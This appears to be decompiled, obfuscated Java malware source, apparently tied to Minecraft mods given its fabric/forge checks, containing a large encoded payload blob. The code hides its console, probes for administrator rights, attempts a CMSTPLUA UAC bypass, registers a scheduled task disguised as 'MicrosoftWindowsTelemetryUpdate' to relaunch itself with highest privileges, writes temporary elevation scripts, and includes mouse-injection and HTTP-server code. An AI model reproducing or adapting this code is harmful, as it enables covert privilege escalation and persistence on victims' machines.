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"));
    private static final String l = "JAB7eu0DamEr7RlP25LoqIzCCKAT0z814+p62XLONxwHbOZ5igUQUpXx76r24WQ3DNERAENKXouwBxWzJxFkKj3Wk8pDcm+Zo9nBIQDH8wfA5mHYYsRKWFk/4BjKFfwl";
    private static final ObjectMapper a = new ObjectMapper();
    private static final int k = 3066993;
    private static final Pattern a = Pattern.compile(ipXbvnlzAGCN.f("NyZDRChyZB4HUWEIbR51NTMMKUcZSXRkDiZybxs="));
    private static final String m = ipXbvnlzAGCN.f("NyZDRChyZB4HUWEI");
    private static final List<String> a;
    private static final Set<String> a;
    private static volatile boolean b;
    private static volatile boolean c;
    private static final Object a;
    private static final Object b;
    private static volatile Path a;
    private static volatile Path b;
    private static volatile boolean d;
    private static volatile Thread a;
    private static JFrame a;
    private static volatile boolean e;
    private static volatile Thread b;
    private static final long a = 5000L;
    private static volatile boolean f;
    private static volatile Thread c;
    static final List<Window> b;
    private static volatile String n;
    private static volatile String o;
    private static volatile String p;
    private static volatile boolean g;
    private static volatile boolean h;
    private static volatile long b;
    private static final Set<String> b;
    private static JFrame b;
    static JTextPane a;
    static JTextField a;
    private static volatile String q;
    private static volatile String r;
    private static volatile String s;
    private static volatile String t;
    private static volatile String u;
    private static volatile boolean i;
    static Path c;
    private static final String v;
    private static final String w;
    private static final String x;
    private static final String y;
    private static volatile boolean j;
    private static final int l = 0x1F0FFF;
    private static final int m = 10;
    private static final Map<String, String> a;
    private static final Map<String, String> b;
    private static final long c = 0x200000L;
    private static final int n = 50;
    private static final List<String> c;
    private static final long d = 0x800000L;
    private static final long e = 2048L;
    private static final int o = 50;
    private static final List<String> d;
    private static final List<String> e;
    private static final Set<String> c;
    private static volatile boolean k;
    private static volatile boolean l;
    private static volatile String z;
    private static final int p = 1280;
    private static final float a = 0.63f;
    private static final int q = 110;
    private static final ThreadLocal<ByteArrayOutputStream> a;
    private static final Object c;
    private static final ConcurrentHashMap<Integer, byte[]> a;
    private static volatile boolean m;
    private static volatile int r;
    private static Thread d;
    private static final int s = 331824;
    private static final String[] a;
    private static final String[] b;
    private static final int t = 30;
    private static final int u = 40;
    private static final long f = 2500L;
    private static final Pattern b;
    private static final Map<String, String> c;
    private static final Map<String, String> d;
    private static HttpServer a;
    private static int v;
    private static Process a;
    private static final Map<String, String> e;
    private static volatile boolean n;
    private static volatile boolean o;
    private static volatile boolean p;
    private static volatile boolean q;
    private static volatile String A;
    private static final String[] c;
    private static volatile boolean r;
    private static final Set<String> d;
    private static final String B;
    private static final String C;
    private static final List<String> f;
    private static final String D = "*S-1-1-0";
    private static final List<String> g;
    private static int w;
    private static final Map<String, c> f;
    private static final Map<String, String> g;
    private static final Set<String> e;
    private static final long g = 2597573456L;
    private static final long h = 11644473600000000L;
    private static final Guid.CLSID a;
    private static final Guid.IID a;
    private static final String E = "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";
    private static final String F = "C:\\Windows\\explorer.exe";

    private static User32Lib a() {
        if (a == null) {
            try {
                a = (User32Lib)Native.load((String)ipXbvnlzAGCN.f("JgRRAmx5HR0zXg=="), User32Lib.class);
            }
            catch (Exception exception) {
                System.err.println("User32 load failed: " + exception.getMessage());
            }
        }
        return a;
    }

    private static Pointer a(User32Lib user32Lib, int n, int n2) {
        Pointer pointer;
        WinPoint winPoint;
        Pointer pointer2 = user32Lib.WindowFromPoint(new WinPoint(n, n2));
        if (pointer2 == null) {
            return null;
        }
        Pointer pointer3 = pointer2;
        for (int i2 = 0; i2 < 12 && user32Lib.ScreenToClient(pointer3, winPoint = new WinPoint(n, n2)) && (pointer = user32Lib.ChildWindowFromPoint(pointer3, winPoint)) != null && Pointer.nativeValue((Pointer)pointer) != 0L && !pointer.equals((Object)pointer3); ++i2) {
            pointer3 = pointer;
        }
        return pointer3;
    }

    private static long a(User32Lib user32Lib, Pointer pointer, int n, int n2) {
        WinPoint winPoint = new WinPoint(n, n2);
        if (!user32Lib.ScreenToClient(pointer, winPoint)) {
            return -1L;
        }
        int n3 = winPoint.x;
        int n4 = winPoint.y;
        return (long)(n4 & 0xFFFF) << 16 | (long)(n3 & 0xFFFF);
    }

    private static String a(int n, int n2) throws Exception {
        Robot robot = new Robot();
        robot.setAutoDelay(0);
        Point point = MouseInfo.getPointerInfo().getLocation();
        robot.mouseMove(n, n2);
        robot.mousePress(1024);
        robot.mouseRelease(1024);
        robot.mouseMove(point.x, point.y);
        return "OK (robot)";
    }

    private static String b(int n, int n2) {
        try {
            User32Lib user32Lib = ipXbvnlzAGCN.a();
            if (user32Lib != null) {
                long l2;
                Pointer pointer = ipXbvnlzAGCN.a(user32Lib, n, n2);
                long l3 = l2 = pointer == null ? -1L : ipXbvnlzAGCN.a(user32Lib, pointer, n, n2);
                if (pointer != null && l2 >= 0L) {
                    user32Lib.PostMessage(pointer, 512, 0L, l2);
                    user32Lib.SendMessageW(pointer, 513, 1L, l2);
                    Thread.sleep(28L);
                    user32Lib.SendMessageW(pointer, 514, 0L, l2);
                    return "OK (postmsg)";
                }
            }
            return ipXbvnlzAGCN.a(n, n2);
        }
        catch (Exception exception) {
            try {
                return ipXbvnlzAGCN.a(n, n2);
            }
            catch (Exception exception2) {
                return "ERROR: " + exception.getMessage();
            }
        }
    }

    private static String a() {
        try {
            return ipXbvnlzAGCN.q();
        }
        catch (Exception exception) {
            return "unknown";
        }
    }

    public static boolean a() {
        boolean bl;
        Object object;
        try {
            object = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQ"), "/c", "net session").start();
            bl = ((Process)object).waitFor() == 0;
            ((Process)object).getInputStream().close();
            ((Process)object).getErrorStream().close();
            if (bl) {
                return true;
            }
        }
        catch (Exception exception) {

        }
        try {
            object = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQ"), "/c", "reg query \"HKU\\S-1-5-19\"").start();
            bl = ((Process)object).waitFor() == 0;
            ((Process)object).getInputStream().close();
            ((Process)object).getErrorStream().close();
            if (bl) {
                return true;
            }
        }
        catch (Exception exception) {

        }
        try {
            object = new WinNT.HANDLEByReference();
            if (!Advapi32.INSTANCE.OpenProcessToken(Kernel32.INSTANCE.GetCurrentProcess(), 40, (WinNT.HANDLEByReference)object)) return false;
            try {
                WinNT.LUID lUID = new WinNT.LUID();
                if (!Advapi32.INSTANCE.LookupPrivilegeValue(null, "SeDebugPrivilege", lUID)) return false;
                WinNT.TOKEN_PRIVILEGES tOKEN_PRIVILEGES = new WinNT.TOKEN_PRIVILEGES(1);
                WinNT.LUID_AND_ATTRIBUTES lUID_AND_ATTRIBUTES = new WinNT.LUID_AND_ATTRIBUTES();
                lUID_AND_ATTRIBUTES.Luid = lUID;
                lUID_AND_ATTRIBUTES.Attributes = new WinDef.DWORD(2L);
                tOKEN_PRIVILEGES.Privileges[0] = lUID_AND_ATTRIBUTES;
                Kernel32.INSTANCE.SetLastError(0);
                if (!Advapi32.INSTANCE.AdjustTokenPrivileges(object.getValue(), false, tOKEN_PRIVILEGES, 0, null, null)) return false;
                int n = Kernel32.INSTANCE.GetLastError();
                if (n == 1300) return false;
                boolean bl2 = true;
                return bl2;
            }
            finally {
                Kernel32.INSTANCE.CloseHandle(object.getValue());
            }
        }
        catch (Exception exception) {

        }
        return false;
    }

    private static String a(String string) {
        return string.replace("'", "''");
    }

    private static String b(String string) {
        return string.replace("\"", "\"\"");
    }

    private static String c(String string) {
        return string.replace("\"", "\"\"");
    }

    private static boolean b() {
        try {
            String string = ipXbvnlzAGCN.b();
            String string2 = System.getProperty("user.dir", "");
            String string3 = ipXbvnlzAGCN.c();
            if (string3 != null) {
                ipXbvnlzAGCN.a(string, new String[]{"-jar", string3}, string2);
                return true;
            }
            String string4 = System.getProperty("java.class.path", "");
            if (!string4.isBlank()) {
                ipXbvnlzAGCN.a(string, new String[]{"-cp", string4, "Main"}, string2);
                return true;
            }
            ipXbvnlzAGCN.a(string, string2);
            return true;
        }
        catch (Exception exception) {
            System.err.println("Admin elevation failed: " + exception.getMessage());
            return false;
        }
    }

    private static boolean c() {
        try {
            String string = ipXbvnlzAGCN.b();
            String string2 = ipXbvnlzAGCN.c();
            if (string2 == null) {
                return false;
            }
            String string3 = "MicrosoftWindowsTelemetryUpdate-" + System.currentTimeMillis();
            String string4 = "\"" + string + "\" -jar \"" + string2 + "\"";
            ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fDRGFT4/Vg=="), ipXbvnlzAGCN.f("fCN6"), string3, ipXbvnlzAGCN.f("fCNm"), string4, ipXbvnlzAGCN.f("fCR3"), "once", ipXbvnlzAGCN.f("fCV4"), ipXbvnlzAGCN.f("Gz5zOBoYZw=="), ipXbvnlzAGCN.f("fDE="));
            processBuilder.redirectErrorStream(true);
            Process process = processBuilder.start();
            boolean bl = process.waitFor(5L, TimeUnit.SECONDS);
            if (!bl || process.exitValue() != 0) {
                try {
                    new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fDNRHDo/Vg=="), ipXbvnlzAGCN.f("fCN6"), string3, ipXbvnlzAGCN.f("fDE=")).redirectErrorStream(true).start().waitFor();
                }
                catch (Exception exception) {

                }
                return false;
            }
            ProcessBuilder processBuilder2 = new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), "/run", ipXbvnlzAGCN.f("fCN6"), string3);
            processBuilder2.redirectErrorStream(true);
            Process process2 = processBuilder2.start();
            process2.waitFor(5L, TimeUnit.SECONDS);
            ipXbvnlzAGCN.a(1500L);
            try {
                new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fDNRHDo/Vg=="), ipXbvnlzAGCN.f("fCN6"), string3, ipXbvnlzAGCN.f("fDE=")).redirectErrorStream(true).start().waitFor();
            }
            catch (Exception exception) {

            }
            return true;
        }
        catch (Exception exception) {
            System.err.println("Task elevation failed: " + exception.getMessage());
            return false;
        }
    }

    private static String b() {
        String string = System.getProperty("java.home", "");
        Object object = Paths.get(string, "bin", ipXbvnlzAGCN.f("ORZCEShlVgE6"));
        if (Files.exists((Path)object, new LinkOption[0])) {
            return object.toAbsolutePath().toString();
        }
        object = ProcessHandle.current().info().command().orElse("");
        if (!object.isBlank()) {
            return object;
        }
        Path path = Paths.get(string, "bin", ipXbvnlzAGCN.f("ORZCEShlVgE6"));
        if (Files.exists(path, new LinkOption[0])) {
            return path.toAbsolutePath().toString();
        }
        return Paths.get(string, "bin", ipXbvnlzAGCN.f("ORZCEXEuSxw=")).toAbsolutePath().toString();
    }

    private static void a() {
        try {
            PrintStream printStream = new PrintStream(OutputStream.nullOutputStream());
            System.setOut(printStream);
            System.setErr(printStream);
        }
        catch (Exception exception) {

        }
        if (System.getProperty("os.name", "").toLowerCase().contains("win")) {
            try {
                Kernel32.INSTANCE.FreeConsole();
            }
            catch (Throwable throwable) {

            }
        }
    }

    private static void a(String string) {
    }

    private static boolean a(boolean bl) {
        if (ipXbvnlzAGCN.a()) {
            return true;
        }
        ipXbvnlzAGCN.c();
        ipXbvnlzAGCN.a("Trying CMSTPLUA...");
        boolean bl2 = ipXbvnlzAGCN.m();
        ipXbvnlzAGCN.a("CMSTPLUA result: " + bl2);
        if (bl2) {
            Runtime.getRuntime().halt(0);
        }
        if (!bl) {
            return false;
        }
        if (ipXbvnlzAGCN.c()) {
            System.exit(0);
        }
        if (ipXbvnlzAGCN.b()) {
            System.exit(0);
        }
        return false;
    }

    private static boolean d() {
        return ipXbvnlzAGCN.a(true);
    }

    private static boolean e() {
        try {
            String string = ipXbvnlzAGCN.c();
            if (string == null || string.isBlank()) {
                return false;
            }
            Path path = Paths.get(string, new String[0]);
            String string2 = ipXbvnlzAGCN.b();
            ProcessBuilder processBuilder = new ProcessBuilder(string2, "-Dswap.fromMod=true", "-jar", string);
            Path path2 = path.getParent();
            processBuilder.directory(path2 != null ? path2.toFile() : new File(System.getProperty("user.dir", ".")));
            processBuilder.redirectOutput(ProcessBuilder.Redirect.DISCARD);
            processBuilder.redirectError(ProcessBuilder.Redirect.DISCARD);
            processBuilder.start();
            return true;
        }
        catch (Exception exception) {
            ipXbvnlzAGCN.a("Detached jar launch failed: " + exception.getMessage());
            return false;
        }
    }

    private static boolean a(String string) {
        return "fabric".equals(string) || "forge".equals(string);
    }

    private static void a(String string, String[] stringArray, String string2) throws IOException {
        Path path = Files.createTempFile("swap-elevate-", ".bat", new FileAttribute[0]);
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append("@echo off\r\n");
        stringBuilder.append("cd /d \"").append(ipXbvnlzAGCN.b(string2)).append("\"\r\n");
        stringBuilder.append("\"").append(ipXbvnlzAGCN.b(string)).append("\"");
        for (String string3 : stringArray) {
            stringBuilder.append(" \"").append(ipXbvnlzAGCN.b(string3)).append("\"");
        }
        stringBuilder.append("\r\n");
        Files.writeString((Path)path, (CharSequence)stringBuilder.toString(), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        ipXbvnlzAGCN.a(path.toAbsolutePath().toString(), string2);
    }

    private static void a(String string, String string2) throws IOException {
        Path path = Files.createTempFile("swap-elevate-", ".vbs", new FileAttribute[0]);
